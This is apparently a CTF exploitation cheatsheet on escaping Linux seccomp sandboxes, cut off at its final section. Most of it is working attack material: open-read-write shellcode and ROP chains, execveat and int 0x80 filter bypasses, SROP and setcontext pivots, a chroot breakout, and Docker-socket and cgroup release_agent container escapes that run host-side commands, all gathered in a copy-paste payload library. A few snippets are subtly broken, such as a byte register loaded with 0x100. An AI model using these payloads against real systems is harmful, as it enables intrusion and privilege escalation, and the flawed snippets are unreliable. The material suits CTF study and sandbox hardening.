# Sandbox / seccomp Escape — Hard CTF Pwn Cheatsheet

> The wall AFTER you get RCE. Challenge gives you arbitrary code execution but blocks `execve("/bin/sh")` via seccomp BPF filter. Your job: **read `/flag` directly** without ever spawning a shell. Or escape the sandbox entirely.
> CTF reality: 90% of sandbox-pwn challenges = pop RCE → build **ORW chain** (open + read + write the flag file). The other 10% = filter bypass via alternate syscalls (openat / execveat / 32-bit int 0x80 / sendfile / process_vm_readv).
> **Beginner path**: read §0–§3 once. Then §4 (ORW shellcode) + §5 (ORW ROP). Those two solve most challenges. §6 (alternative syscalls) is for hard mode.

---

## 0. The mental model (read this first)

Every sandbox-pwn challenge has 4 walls:

1. **RCE wall** — do you already have arbitrary code execution? (Sandbox cheatsheet assumes you do — chain after stack/heap/format-string.)
2. **Syscall wall** — which syscalls does seccomp allow? Read the filter (§3).
3. **Target wall** — where's the flag? (Usually `/flag`, `/flag.txt`, `flag.txt` in CWD, or `/home/ctf/flag`.) What can you reach with allowed syscalls?
4. **Escape wall** (rare) — can you escape seccomp entirely via kernel/architecture bug?

**Easy CTF** = walls 1+2 only — read the filter, build ORW with allowed syscalls.
**Hard CTF** = wall 2 restricts you to weird syscalls (only `openat`, only `pread`, no `write` but `sendfile` is open).
**Brutal CTF** = wall 2 restricts to syscalls that don't obviously help — must chain `process_vm_readv`, `mmap` + `pwrite`, side channels.

### Signals it's a sandbox challenge

- Challenge mentions "seccomp", "sandbox", "jail", "no shell", "blocked execve".
- Binary calls `prctl(PR_SET_NO_NEW_PRIVS, 1)` followed by `prctl(PR_SET_SECCOMP, 2, &prog)` — seccomp BPF activation.
- Or `seccomp_init` / `seccomp_rule_add` / `seccomp_load` (libseccomp).
- You get RCE but `execve` immediately SIGKILLs.
- `strace ./chal < exploit` shows `+++ killed by SIGSYS +++` or `SIGKILL`.
- Binary has unusually small set of imports — only `read`, `write`, `open` (or `openat`).
- Flag file path mentioned in challenge description.

### Identification probes

```bash
# Find the seccomp filter
seccomp-tools dump ./chal

# Run + see what kills your exploit
strace -f -e trace=all ./chal < exploit 2>&1 | tail -50

# Look for prctl in disasm
objdump -d ./chal | grep -A 3 prctl
```

---

## 1. Background — what seccomp does

**seccomp** = Secure Computing Mode. Linux kernel feature.

Two modes:
- **STRICT** (mode 1): allows only `read`, `write`, `_exit`, `sigreturn`. Rare.
- **BPF (FILTER)** (mode 2): user-defined BPF program decides per-syscall.

The BPF program runs on every syscall. It inspects the syscall number and arguments, then returns:
- `SECCOMP_RET_ALLOW` — let it pass.
- `SECCOMP_RET_KILL` (process) — SIGKILL.
- `SECCOMP_RET_KILL_THREAD` — kill thread.
- `SECCOMP_RET_TRAP` — SIGSYS.
- `SECCOMP_RET_ERRNO` — return error code.
- `SECCOMP_RET_LOG` — log only.
- `SECCOMP_RET_TRACE` — notify tracer.

### 1.1 Activation flow (in source)

```c
prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0);
prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog);
// Or via libseccomp:
ctx = seccomp_init(SCMP_ACT_KILL);
seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(read), 0);
seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(write), 0);
seccomp_load(ctx);
```

After load: every syscall checked. Filter persists across `execve`.

### 1.2 No syscall escape

Within a sandboxed process, you cannot disable the filter (the filter itself blocks `prctl`/`seccomp` calls). Your only options:
- Use syscalls the filter allows.
- Switch architecture (run a 32-bit syscall on a 64-bit binary — filter may only see x86_64 numbers).
- Exploit a kernel bug.

### 1.3 Syscall numbers

| Syscall | x86_64 # | x86 (32-bit) # |
|---|---|---|
| read | 0 | 3 |
| write | 1 | 4 |
| open | 2 | 5 |
| close | 3 | 6 |
| stat | 4 | 106 |
| fstat | 5 | 108 |
| lseek | 8 | 19 |
| mmap | 9 | 192 (mmap2) |
| mprotect | 10 | 125 |
| munmap | 11 | 91 |
| pread64 | 17 | 180 |
| pwrite64 | 18 | 181 |
| readv | 19 | 145 |
| writev | 20 | 146 |
| dup | 32 | 41 |
| dup2 | 33 | 63 |
| sendfile | 40 | 187 |
| socket | 41 | (via socketcall 102 sys_socket) |
| connect | 42 | (102 sys_connect) |
| execve | 59 | 11 |
| exit | 60 | 1 |
| ptrace | 101 | 26 |
| syslog | 103 | 103 |
| sigreturn | 15 | 119 |
| rt_sigreturn | 15 | 173 |
| openat | 257 | 295 |
| pread (newer) | 17 | 180 |
| splice | 275 | 313 |
| process_vm_readv | 310 | 365 |
| process_vm_writev | 311 | 366 |
| openat2 | 437 | n/a |
| execveat | 322 | 358 |
| memfd_create | 319 | 356 |
| io_uring_setup | 425 | n/a |

(`/usr/include/asm/unistd_64.h` and `/usr/include/asm/unistd_32.h` for full list.)

---

## 2. Reading the BPF filter — `seccomp-tools dump`

The critical first step. Install:

```bash
gem install seccomp-tools
```

Then:

```bash
seccomp-tools dump ./chal
```

Sample output:

```
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x05 0xc000003e  if (A != ARCH_X86_64) goto 0007
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x03 0xffffffff  if (A != 0xffffffff) goto 0008
 0005: 0x15 0x02 0x00 0x0000003b  if (A == execve) goto 0008
 0006: 0x15 0x01 0x00 0x000000af  if (A == prctl) goto 0008
 0007: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0008: 0x06 0x00 0x00 0x00000000  return KILL
```

**Reading this**:
- Lines 0001–0002: Check architecture. If not x86_64 → kill.
- Lines 0003–0006: Blacklist `execve` (0x3b = 59) and `prctl` (0xaf = 175).
- Line 0007: Allow everything else.
- Line 0008: Kill.

**Inverted form** (whitelist):
```
if (A == read) goto ALLOW
if (A == write) goto ALLOW
if (A == open) goto ALLOW
...
return KILL
```

Most CTF filters are whitelist-style.

### 2.1 Quick interpretation

After running `seccomp-tools dump`, ask:
- Is `execve` (59) blocked? → can't get shell directly.
- Is `open` (2) allowed? → ORW reachable.
- Is `openat` (257) allowed? → ORW reachable.
- Is `write` (1) allowed? → can output flag.
- Is `sendfile` (40) allowed? → write-replacement.
- Is `read` (0) allowed? → required for ORW.
- Are 32-bit syscalls (arch check) properly enforced? → if not, int 0x80 trick.

### 2.2 Common CTF filter shapes

| Filter pattern | What you do |
|---|---|
| Whitelist: read, write, open, close, exit | ORW classic |
| Whitelist: read, write, openat, close, exit | ORW with openat |
| Blacklist: execve only | use anything else; `execveat` may still work |
| Whitelist: only read, write, exit (no open!) | use mmap of /proc/self/mem; or splice; or process_vm_readv |
| Strict mode | `read`, `write`, `_exit`, `sigreturn` only — flag in pre-opened FD |
| 32-bit arch missing | int 0x80 escape |

### 2.3 libseccomp-style filter

When source uses libseccomp:

```c
seccomp_init(SCMP_ACT_KILL);                       // default kill
seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(read), 0);
// ...
seccomp_load(ctx);
```

Read the source/symbols to identify rules. `seccomp_rule_add` shows each allowed syscall.

---

## 3. ORW — the universal escape chain ⭐⭐⭐

When `execve` is blocked but `open`/`read`/`write` allowed:

```c
fd = open("/flag", 0);             // O_RDONLY = 0
read(fd, buf, 0x100);              // read flag into buffer
write(1, buf, 0x100);              // write to stdout (fd 1)
```

This is the canonical "win" for sandboxed pwn. Build it as shellcode or ROP.

### 3.1 Path-on-disk variants to try

```
/flag
/flag.txt
flag.txt              (CWD)
./flag                (CWD)
/home/ctf/flag
/root/flag
/srv/app/flag
/tmp/flag
```

Often the challenge description tells you. Default: `/flag`.

### 3.2 O_RDONLY = 0 — useful trick

The `open` flag for read-only is just `0`. So `mov rsi, 0` is sufficient — no need for `O_RDONLY` constant.

### 3.3 FD numbers

After successful open of the only opened file in your context, fd = 3 (stdin=0, stdout=1, stderr=2, then next available).

But if previous code opened other files, fd could be higher. Safer: capture from rax (open returns fd in rax).

---

## 4. ORW shellcode (x86_64 assembly)

### 4.1 Pwntools shellcraft (the auto-generator)

```python
from pwn import *
context.arch = 'amd64'

shellcode = shellcraft.amd64.linux.cat('/flag')             # reads /flag, prints
shellcode = shellcraft.amd64.linux.open_read_write('/flag', 1, 0x100, 1)  # explicit ORW
shellcode = shellcraft.amd64.linux.readfile('/flag', 1)     # alias

assembled = asm(shellcode)
print(disasm(assembled))                                     # verify
```

### 4.2 Manual ORW shellcode

```asm
; x86_64 ORW reading /flag, writing to stdout
; size: ~50 bytes

xor    rax, rax
push   rax                  ; null terminator
mov    rbx, 0x67616c662f     ; "/flag" little-endian
push   rbx
mov    rdi, rsp              ; rdi = "/flag"
xor    rsi, rsi              ; flags = O_RDONLY (0)
xor    rdx, rdx              ; mode = 0
mov    al, 2                 ; syscall #2 = open
syscall

mov    rdi, rax              ; fd
mov    rsi, rsp              ; reuse stack buf
mov    dl, 0x40              ; count
xor    rax, rax              ; syscall #0 = read
syscall

mov    rdx, rax              ; nread
mov    rdi, 1                ; stdout
xor    rax, rax
mov    al, 1                 ; syscall #1 = write
syscall

; exit cleanly (optional)
mov    al, 60                ; syscall #60 = exit
xor    rdi, rdi
syscall
```

### 4.3 Compact version

```python
shellcode = b''.join([
    asm('xor rsi, rsi'),
    asm('push rsi'),
    asm('mov rax, 0x67616c662f'),
    asm('push rax'),
    asm('mov rdi, rsp'),
    asm('mov al, 2; syscall'),                     # open
    asm('mov rdi, rax; mov rsi, rsp; mov dl, 0x100; xor rax, rax; syscall'),  # read
    asm('mov rdx, rax; mov rsi, rsp; mov rdi, 1; mov al, 1; syscall'),         # write
])
```

### 4.4 Where to put shellcode

You need WRITE+EXEC pages. With NX:
- Stack: usually no exec.
- Heap: usually no exec.
- `.text` is RX but not writable.
- mmap with PROT_EXEC.

If your sandbox blocks `mprotect` too, you must do **pure ROP** (§5).

If `mmap` allowed: mmap RWX, copy shellcode there, jump.

### 4.5 Shellcode jail variants

Some challenges:
- Filter shellcode bytes (no `0x0f 0x05` = `syscall`) — need encoded shellcode.
- Limited shellcode size (32 bytes) — use ORW carefully without bloat.
- Read-only buffer — use ROP.
- Forced 32-bit input — write 32-bit shellcode.

---

## 5. ORW ROP chain ⭐⭐⭐

When you can't inject shellcode (NX, mprotect blocked, etc.), build ORW as a ROP chain.

### 5.1 The gadgets you need

```
pop rax; ret           ; set syscall #
pop rdi; ret           ; arg 1
pop rsi; ret           ; arg 2
pop rdx; ret           ; arg 3
syscall                ; or syscall; ret
```

Find them:

```bash
ROPgadget --binary ./chal --only "pop|ret" | grep -E "rax|rdi|rsi|rdx"
ROPgadget --binary ./chal --only "syscall" --depth 10
ROPgadget --binary ./libc.so.6 --only "syscall"
```

Often `syscall; ret` is in libc. After libc leak, you can use it.

### 5.2 Universal ORW ROP template

```python
from pwn import *
context.binary = elf = ELF('./chal')
libc = ELF('./libc.so.6')

# Set up: assume you have libc leaked
libc.address = libc_leak - libc.symbols['puts']

# Gadgets
pop_rax = libc.address + 0x44c70                # find: `pop rax ; ret`
pop_rdi = elf.symbols.get('pop_rdi') or 0x40123a
pop_rsi = libc.address + 0x2601f                # `pop rsi ; ret`
pop_rdx = libc.address + 0x1429c0                # `pop rdx ; ret`  (may be `pop rdx ; pop rbx ; ret`)
syscall = libc.address + 0x630a9                # `syscall ; ret`
bss     = elf.bss(0x100)

# Need '/flag\x00' in writable memory — write it via read first
# Step 1: read(0, bss, 8) to write "/flag\x00"
# Step 2: open(bss, 0) = fd
# Step 3: read(fd, bss, 0x100)
# Step 4: write(1, bss, 0x100)

payload  = b'A' * 72                            # padding to saved RIP

# 1. read /flag string into bss
payload += p64(pop_rax) + p64(0)                # sys_read
payload += p64(pop_rdi) + p64(0)                # fd 0 (stdin)
payload += p64(pop_rsi) + p64(bss)
payload += p64(pop_rdx) + p64(8)
payload += p64(syscall)

# 2. open(bss, 0)
payload += p64(pop_rax) + p64(2)                # sys_open
payload += p64(pop_rdi) + p64(bss)
payload += p64(pop_rsi) + p64(0)
payload += p64(syscall)

# 3. read(fd, bss+0x10, 0x100)
# Note: fd is in rax after open; we need it in rdi.
# Use a `mov rdi, rax ; ret` gadget OR assume fd = 3.
mov_rdi_rax = libc.address + 0x99999            # need to find this gadget
payload += p64(mov_rdi_rax)
# OR
payload += p64(pop_rdi) + p64(3)                # assume fd=3

payload += p64(pop_rax) + p64(0)                # sys_read
payload += p64(pop_rsi) + p64(bss + 0x10)
payload += p64(pop_rdx) + p64(0x100)
payload += p64(syscall)

# 4. write(1, bss+0x10, 0x100)
payload += p64(pop_rax) + p64(1)                # sys_write
payload += p64(pop_rdi) + p64(1)                # stdout
payload += p64(pop_rsi) + p64(bss + 0x10)
payload += p64(pop_rdx) + p64(0x100)
payload += p64(syscall)

io.sendline(payload)
io.sendline(b'/flag\x00')                       # input for read
io.interactive()
```

### 5.3 Assume fd = 3 (simplification)

If your program isn't opening other files first, the result of `open` will be fd=3. Use `pop rdi; 3` instead of needing `mov rdi, rax`.

### 5.4 If `/flag` is at known address

If the binary contains the string `/flag` in `.rodata` (e.g., it's printed somewhere), just use its address — skip step 1.

```bash
strings -t x ./chal | grep flag
# 002034 /flag
flag_addr = elf.address + 0x2034
```

### 5.5 pwntools auto-build

```python
rop = ROP([elf, libc])
rop.read(0, bss, 8)
rop.open(bss, 0)
rop.read(3, bss + 0x10, 0x100)
rop.write(1, bss + 0x10, 0x100)
payload = b'A'*72 + rop.chain()
io.sendline(payload)
io.sendline(b'/flag\x00')
```

When binary is statically linked, pwntools picks gadgets from the binary itself.

---

## 6. Alternative syscalls (when basic blocked)

### 6.1 `openat` (#257) instead of `open` (#2)

`open` blocked, but `openat` often missed in filters.

```c
openat(AT_FDCWD, "/flag", 0)
```

`AT_FDCWD = -100`.

```python
payload += p64(pop_rax) + p64(257)              # openat
payload += p64(pop_rdi) + p64(-100 & 0xffffffffffffffff)
payload += p64(pop_rsi) + p64(flag_addr)
payload += p64(pop_rdx) + p64(0)
payload += p64(syscall)
```

### 6.2 `openat2` (#437) — even newer

When `openat` also blocked:

```c
struct open_how how = { .flags = 0 };
openat2(AT_FDCWD, "/flag", &how, sizeof(how))
```

### 6.3 `pread64` (#17) instead of `read` (#0)

```c
pread(fd, buf, count, offset)
```

Same idea: read from FD without changing position. Works when filter blocks just `read`.

### 6.4 `readv` (#19) — scatter-gather read

```c
struct iovec iov = {.iov_base = buf, .iov_len = count};
readv(fd, &iov, 1)
```

### 6.5 `sendfile` (#40) — transfer FD-to-FD

When `write` blocked but `sendfile` allowed:

```c
sendfile(1, fd, NULL, count)        // copy from fd to stdout
```

Bypasses write entirely.

### 6.6 `splice` (#275) — fd-to-fd via pipe

```c
splice(fd, NULL, pipe[1], NULL, count, 0);
splice(pipe[0], NULL, 1, NULL, count, 0);
```

Same idea. Requires `pipe2`/`pipe` too.

### 6.7 `execveat` (#322) — when `execve` blocked

```c
execveat(AT_FDCWD, "/bin/sh", argv, envp, 0)
```

Many filters miss this. Try first!

### 6.8 `process_vm_readv` (#310) — read another process

If you can spawn a child process that holds the flag in memory:

```c
process_vm_readv(target_pid, local_iov, 1, remote_iov, 1, 0);
```

Useful for cross-process exfil within sandbox.

### 6.9 `mmap` + read /proc/self/mem trick

If `mmap` allowed but `read` blocked:

```c
fd = open("/proc/self/mem", O_RDWR);
mmap(...)                                          // map something
// OR use pread/pwrite on /proc/self/mem
```

Read-from-/proc/self/mem bypasses some sandboxes.

### 6.10 `memfd_create` + `execveat`

Create anonymous file in memory, write shellcode/binary, execute:

```c
fd = memfd_create("x", 0);
write(fd, blob, blob_size);
execveat(fd, "", NULL, NULL, AT_EMPTY_PATH);
```

Bypasses filters that allow `read`/`write` but block `open`/`execve`.

### 6.11 `socketcall` (32-bit) replacements

On 32-bit, `socket`, `connect`, etc. are multiplexed through `socketcall` (#102). Filter must match this too.

---

## 7. Architecture switch — int 0x80 trick ⭐⭐⭐

Many seccomp filters check ONLY `x86_64` syscall numbers. They forget the 32-bit syscall ABI is still accessible via `int 0x80` instruction.

When filter is incomplete:

```asm
; 32-bit execve via int 0x80 in a 64-bit binary
mov eax, 11                ; 32-bit sys_execve = 11
mov ebx, addr_of_binsh     ; arg 1
xor ecx, ecx               ; arg 2 (argv)
xor edx, edx               ; arg 3 (envp)
int 0x80
```

In pwntools:

```python
shellcode = b''.join([
    asm('mov rbx, 0x68732f6e69622f', arch='amd64'),    # "/bin/sh\x00"
    asm('push 0', arch='amd64'),
    asm('push rbx', arch='amd64'),
    asm('mov ebx, esp', arch='amd64'),                  # 32-bit arg
    asm('xor ecx, ecx', arch='amd64'),
    asm('xor edx, edx', arch='amd64'),
    asm('mov eax, 0xb', arch='amd64'),
    asm('int 0x80', arch='amd64'),
])
```

### 7.1 Check if int 0x80 works

```bash
seccomp-tools dump ./chal | grep -i "arch"
```

If the filter checks `arch != AUDIT_ARCH_X86_64` and KILLs → 32-bit syscalls also blocked.
If filter just runs the same rule for any arch → 32-bit syscall numbers might NOT match `execve` (32-bit execve = 11, but 64-bit syscall 11 = `munmap`!) → BYPASS.

**The key insight**: syscall numbers differ between arches. If filter blocks `execve` (which is 59 on x86_64), but you use `int 0x80` with eax=11 (x86 execve = 11), the filter sees `nr == 11` and (in many implementations) compares against x86_64 numbers — not blocked.

### 7.2 When to use

If the filter has:
```
if (A != ARCH_X86_64) goto KILL
```
→ blocked.

If the filter has:
```
A = sys_number (without checking arch)
if (A == 59) goto KILL                      // 64-bit execve only
```
→ `int 0x80` with eax=11 bypasses (11 ≠ 59 by filter).

---

## 8. SROP (Sigreturn-Oriented Programming) — sandbox-friendly

When gadgets are scarce or static binary has odd registers, SROP sets ALL registers from a fake `siginfo` struct.

```python
from pwn import *
context.arch = 'amd64'

frame = SigreturnFrame()
frame.rax = 59                                # execve
frame.rdi = binsh
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_gadget

payload  = b'A'*offset
payload += p64(pop_rax) + p64(15)             # rt_sigreturn
payload += p64(syscall_gadget)
payload += bytes(frame)
```

SROP is useful when:
- Static binary, few gadgets.
- Sandbox allows `sigreturn` (15) and `read` and target syscall.
- Need to set many registers (e.g., setcontext-style).

If `execve` is blocked in seccomp, use SROP to set up ORW syscalls instead.

---

## 9. setcontext gadget — universal sandbox bootstrap

`setcontext+61` (offset varies per glibc) restores all registers from a `ucontext_t` at rdx. Place a fake ucontext at known address, set rdx, jump to gadget → instant control of all regs.

```python
# Find: objdump -d libc.so.6 | grep -A 50 "<setcontext>"
# Look for the "mov rsp, [rdx+0xa0]" instruction. Offset from setcontext = ~61.
setcontext_61 = libc.symbols['setcontext'] + 61

# Build fake ucontext at known address (e.g., bss or heap)
ucontext_addr = bss + 0x100

ucontext = bytearray(0x200)
ucontext[0xa0:0xa8] = p64(new_rsp)            # restore rsp to here (pivot to ROP)
ucontext[0xa8:0xb0] = p64(new_rip)            # rip
ucontext[0x68:0x70] = p64(rdi_value)
ucontext[0x70:0x78] = p64(rsi_value)
ucontext[0x80:0x88] = p64(rcx_value)
ucontext[0x88:0x90] = p64(r8_value)           # ucontext.uc_mcontext.gregs[REG_R8]
ucontext[0x90:0x98] = p64(r9_value)
ucontext[0x98:0xa0] = p64(rax_value)
# ... etc.

# Set rdx to ucontext_addr before jumping
pop_rdx = ...
rop = b''
rop += p64(pop_rdx) + p64(ucontext_addr)
rop += p64(setcontext_61)
```

In sandbox context: setcontext loads a ucontext containing an ORW ROP chain → start of ORW.

This is the modern "heap exploit → sandbox-bypass ORW" pivot.

---

## 10. Common allowed-syscall scenarios

### 10.1 Whitelist: read/write/open/close/exit

Classic ORW. Use §5 template.

### 10.2 Whitelist: only read/write/openat/close/exit

Replace open with openat:

```python
payload += p64(pop_rax) + p64(257)              # openat
payload += p64(pop_rdi) + p64(-100 & MASK)      # AT_FDCWD
payload += p64(pop_rsi) + p64(flag_addr)
payload += p64(pop_rdx) + p64(0)
payload += p64(syscall)
```

### 10.3 Whitelist: only read/write/exit (no open!)

Flag is in an already-opened FD. Try fds 0-100:

```python
for fd in range(3, 100):
    # read(fd, bss, 0x100); write(1, bss, 0x100)
    payload += ... read ...
    payload += ... write ...
```

Or read /proc/self/mem at known flag location:
- Open `/proc/self/maps` (already open? Or use other tactic).
- mmap the file via fd.

### 10.4 Whitelist with `mmap`

mmap lets you map files or RWX memory:

```c
fd = open("/flag", 0);
addr = mmap(NULL, 0x1000, PROT_READ, MAP_SHARED, fd, 0);
write(1, addr, 0x100);
```

### 10.5 `sendfile` substitute for write

When write blocked:

```c
fd = open("/flag", 0);
sendfile(1, fd, NULL, 0x100);
```

`sendfile` writes to stdout (fd 1) from another fd. Filter often misses.

### 10.6 No write at all (read-only sandbox)

Build a side-channel: open the flag, read it, then use the data to make a syscall that LEAKS the value through error codes / timing.

Example: `mmap` with offset = flag's first byte → mmap returns different errors based on byte value → leak byte by byte.

Or: open/close in a loop based on flag bits → time-based leak via parent observing.

### 10.7 No read, only mmap + write

```c
fd = open("/flag", 0);
addr = mmap(NULL, 0x1000, PROT_READ, MAP_PRIVATE, fd, 0);
write(1, addr, 0x100);
```

---

## 11. chroot escape

When sandboxed via chroot (not seccomp), classic escape:

```c
mkdir("foo", 0755);
chroot("foo");
for (int i = 0; i < 1024; i++) chdir("..");
chroot(".");
// Now PWD is at real root
execve("/bin/sh", ...);
```

Why it works: chroot doesn't chdir; the open file descriptor / cwd points OUTSIDE the chroot. `chdir("..")` after a fresh chroot walks up out of the jail.

Requires CAP_SYS_CHROOT capability. Rare in modern container setups.

---

## 12. Namespace / container escape

### 12.1 Docker socket

If `/var/run/docker.sock` is mounted into the container:

```bash
curl --unix-socket /var/run/docker.sock http://x/containers/create -d '{...mount host /:/host...}'
```

Create privileged container, mount host root → read flag from host filesystem.

### 12.2 Capability check

```bash
capsh --print
# CAP_SYS_ADMIN, CAP_DAC_OVERRIDE → near-full root
```

### 12.3 cgroup escape

Write to `/sys/fs/cgroup/release_agent`:

```bash
echo '#!/bin/sh\ncat /flag > /tmp/out' > /tmp/x.sh && chmod +x /tmp/x.sh
echo /tmp/x.sh > /sys/fs/cgroup/.../release_agent
# Trigger cgroup release → root-context script runs
```

### 12.4 Unprivileged user namespace

```c
unshare(CLONE_NEWUSER | CLONE_NEWNS);
// Now you're "root" inside the new namespace; map yourself to actual root...
```

Sometimes can escape via mount/bind tricks afterward.

---

## 13. ptrace-based jails

Some challenges use `ptrace` as the jailer (parent attaches, monitors syscalls, decides). Bypass:

- Spawn a child via clone/fork — child may not be ptraced.
- Send `PTRACE_DETACH` to parent (if you have ptrace allowed).
- Race condition between syscall check and execution.

Rare. Read source if available.

---

## 14. Bytes-restricted shellcode (sandbox + shellcode jail)

When shellcode bytes are restricted (alphanumeric only, no nulls, no specific bytes):

```python
# Alphanumeric shellcode (x86 only — for x86_64 use other encoders)
shellcode = asm(shellcraft.amd64.linux.cat('/flag'))
encoded = encoders.alphanumeric.amd64(shellcode)
```

Or use **alpha3** (x86) — http://alpha3.haxx.in/

Or "egghunter": small unrestricted-byte hunter searches memory for a magic prefix + jumps to large unrestricted shellcode placed elsewhere.

---

## 15. Recent CTF sandbox archetypes (2023–2026)

| Pattern | Setup | Win |
|---|---|---|
| **Stack BoF + seccomp (ORW)** | classical | ROP `open`, `read`, `write` |
| **Heap UAF + seccomp** | tcache poisoning → arbitrary write | overwrite hook with setcontext → ORW |
| **FSB + seccomp** | format-string leak/write | leak libc, write GOT → ORW ROP |
| **Shellcode-only sandbox + ORW shellcode** | RWX page provided | shellcraft.cat('/flag') |
| **Open blocked, openat allowed** | filter miss | openat(AT_FDCWD, ...) |
| **Execve blocked, execveat allowed** | filter miss | execveat(/bin/sh) |
| **Read blocked, pread allowed** | rare | pread |
| **Write blocked, sendfile allowed** | classic | sendfile(1, fd, NULL, count) |
| **int 0x80 bypass** | filter doesn't check arch | 32-bit syscall set |
| **No syscall whitelist clarity** | dump filter | identify allowed set |
| **memfd_create + execveat** | small attack surface | RWX in-memory binary, exec it |
| **/proc/self/mem read** | open blocked but /proc accessible | mmap /proc/self/mem |
| **process_vm_readv** | multi-process layout | read flag from another process |
| **mmap of /flag** | when write blocked | mmap PROT_READ, output via stdout |
| **Side-channel leak** | no read at all | mmap return code as oracle |
| **Static binary + SROP** | scarce gadgets | sigreturn frame for ORW |
| **setcontext gadget chain** | heap exploit → sandbox | setcontext → ORW ROP |
| **Docker socket escape** | mounted /var/run/docker.sock | privileged container |
| **chroot escape** | minimal jail | classic chdir+chroot |
| **cgroup release_agent** | unprivileged cgroup | host-side root command |

---

## 16. Decision tree (top-down per challenge)

```
1. Confirm sandbox active:
   $ seccomp-tools dump ./chal

2. Read filter:
   ├─ List allowed syscalls.
   ├─ Check if 32-bit (int 0x80) is also blocked (arch enforcement).

3. Is execve allowed?
   ├─ YES → just spawn /bin/sh. (Probably not a sandbox challenge then.)
   └─ NO  → must build ORW.

4. Is open allowed?
   ├─ YES → ORW open/read/write.
   ├─ NO (but openat allowed) → ORW openat(AT_FDCWD, ...).
   └─ NO (neither) → mmap + /proc/self/mem trick OR pre-opened FD scan.

5. Is read allowed?
   ├─ YES → standard ORW.
   ├─ NO (but pread allowed) → pread instead.
   └─ NO (but mmap allowed) → mmap the file directly.

6. Is write allowed?
   ├─ YES → write(1, buf, N) for output.
   ├─ NO (but sendfile allowed) → sendfile(1, fd, NULL, N).
   ├─ NO (but writev allowed) → writev.
   └─ NO any output → side channel (timing / errno oracle).

7. Build the chain:
   ├─ Have shellcode region? → shellcraft.linux.cat('/flag')
   ├─ ROP only? → pwntools ROP with [elf, libc] sources
   ├─ Tiny primitives? → setcontext to bootstrap full ucontext

8. Architecture switch:
   ├─ If arch check missing → int 0x80 with 32-bit syscall numbers.

9. Exfil channel:
   ├─ stdout (write fd=1) standard.
   ├─ If no write → timing side channel.
   ├─ If network sandbox → use the connection.
```

---

## 17. Defense → bypass quick map

| Defense | Bypass |
|---|---|
| seccomp blocks `execve` | Use ORW (open/read/write) |
| Blocks `open` | Use `openat` or `openat2` |
| Blocks `read` | Use `pread`, `readv`, mmap |
| Blocks `write` | Use `sendfile`, `writev` |
| Blocks `execve` AND `execveat` | Must use ORW; no shell |
| Strict arch check (x86_64 only) | No int 0x80 escape — pure ORW |
| Filter on syscall # only (no arch) | int 0x80 with 32-bit syscall numbers |
| chroot | classic chdir/.. trick |
| AppArmor / SELinux | Different syscalls might be allowed; check policy |
| ptrace jailer | Spawn child, race |
| Docker container | Find Docker socket / cgroup / mounted host paths |
| User namespace | Inherit-then-escape via mount |
| Read-only filesystem | Can't write — adapt ORW to read-only |
| seccomp + ASLR + NX + canary stacked | Standard pwn — plus ORW for the final step |

---

## 18. Payload library (copy-paste)

### 18.1 Dump filter

```bash
seccomp-tools dump ./chal
seccomp-tools dump ./chal -f raw                 # raw BPF
seccomp-tools emu ./chal '{nr: 59}'              # query: what happens on execve?
```

### 18.2 ORW shellcode (pwntools, default)

```python
from pwn import *
context.arch = 'amd64'
shellcode = asm(shellcraft.amd64.linux.cat('/flag'))
```

### 18.3 ORW shellcode manual (size-optimized)

```python
shellcode = asm('''
    xor rax, rax
    push rax
    mov rbx, 0x67616c662f
    push rbx
    mov rdi, rsp
    xor rsi, rsi
    mov al, 2
    syscall                    /* open("/flag", 0) */
    mov rdi, rax
    mov rsi, rsp
    mov dl, 0x40
    xor rax, rax
    syscall                    /* read(fd, rsp, 0x40) */
    mov rdx, rax
    mov rdi, 1
    mov rsi, rsp
    mov rax, 1
    syscall                    /* write(1, rsp, n) */
''')
```

### 18.4 ORW ROP chain (pwntools auto)

```python
from pwn import *
context.binary = elf = ELF('./chal')
libc = ELF('./libc.so.6')
libc.address = libc_leak - libc.symbols['puts']

rop = ROP([elf, libc])
rop.read(0, elf.bss(0x100), 8)                  # read "/flag\x00\x00\x00" into bss
rop.open(elf.bss(0x100), 0)
rop.read(3, elf.bss(0x200), 0x100)              # assume fd=3
rop.write(1, elf.bss(0x200), 0x100)

payload = b'A'*offset + rop.chain()
io.sendline(payload)
io.sendline(b'/flag\x00')
```

### 18.5 openat variant

```python
rop.raw(pop_rax) ; rop.raw(257)
rop.raw(pop_rdi) ; rop.raw(0xffffffffffffff9c)    # AT_FDCWD
rop.raw(pop_rsi) ; rop.raw(flag_addr)
rop.raw(pop_rdx) ; rop.raw(0)
rop.raw(syscall)
```

### 18.6 execveat (skipping execve filter)

```python
# execveat(AT_FDCWD, "/bin/sh", argv, envp, 0)
rop.raw(pop_rax) ; rop.raw(322)
rop.raw(pop_rdi) ; rop.raw(0xffffffffffffff9c)
rop.raw(pop_rsi) ; rop.raw(binsh_addr)
rop.raw(pop_rdx) ; rop.raw(0)                     # argv
rop.raw(pop_rcx) ; rop.raw(0)                     # envp
rop.raw(pop_r8)  ; rop.raw(0)                     # flags
rop.raw(syscall)
```

### 18.7 sendfile (when write blocked)

```python
rop.raw(pop_rax) ; rop.raw(40)
rop.raw(pop_rdi) ; rop.raw(1)                     # out_fd = stdout
rop.raw(pop_rsi) ; rop.raw(3)                     # in_fd = open'd flag
rop.raw(pop_rdx) ; rop.raw(0)                     # offset (NULL)
rop.raw(pop_r10) ; rop.raw(0x100)                 # count
rop.raw(syscall)
```

### 18.8 int 0x80 32-bit shellcode in 64-bit

```python
context.arch = 'amd64'
shellcode = asm('''
    mov ebx, %d
    xor ecx, ecx
    mov al, 5                  /* sys_open (32-bit) */
    int 0x80
    mov ebx, eax
    xor eax, eax
    mov al, 3                  /* sys_read */
    mov ecx, esp
    mov edx, 0x40
    int 0x80
    mov al, 4                  /* sys_write */
    mov ebx, 1
    int 0x80
''' % flag_str_addr)
```

### 18.9 memfd_create + execveat

```python
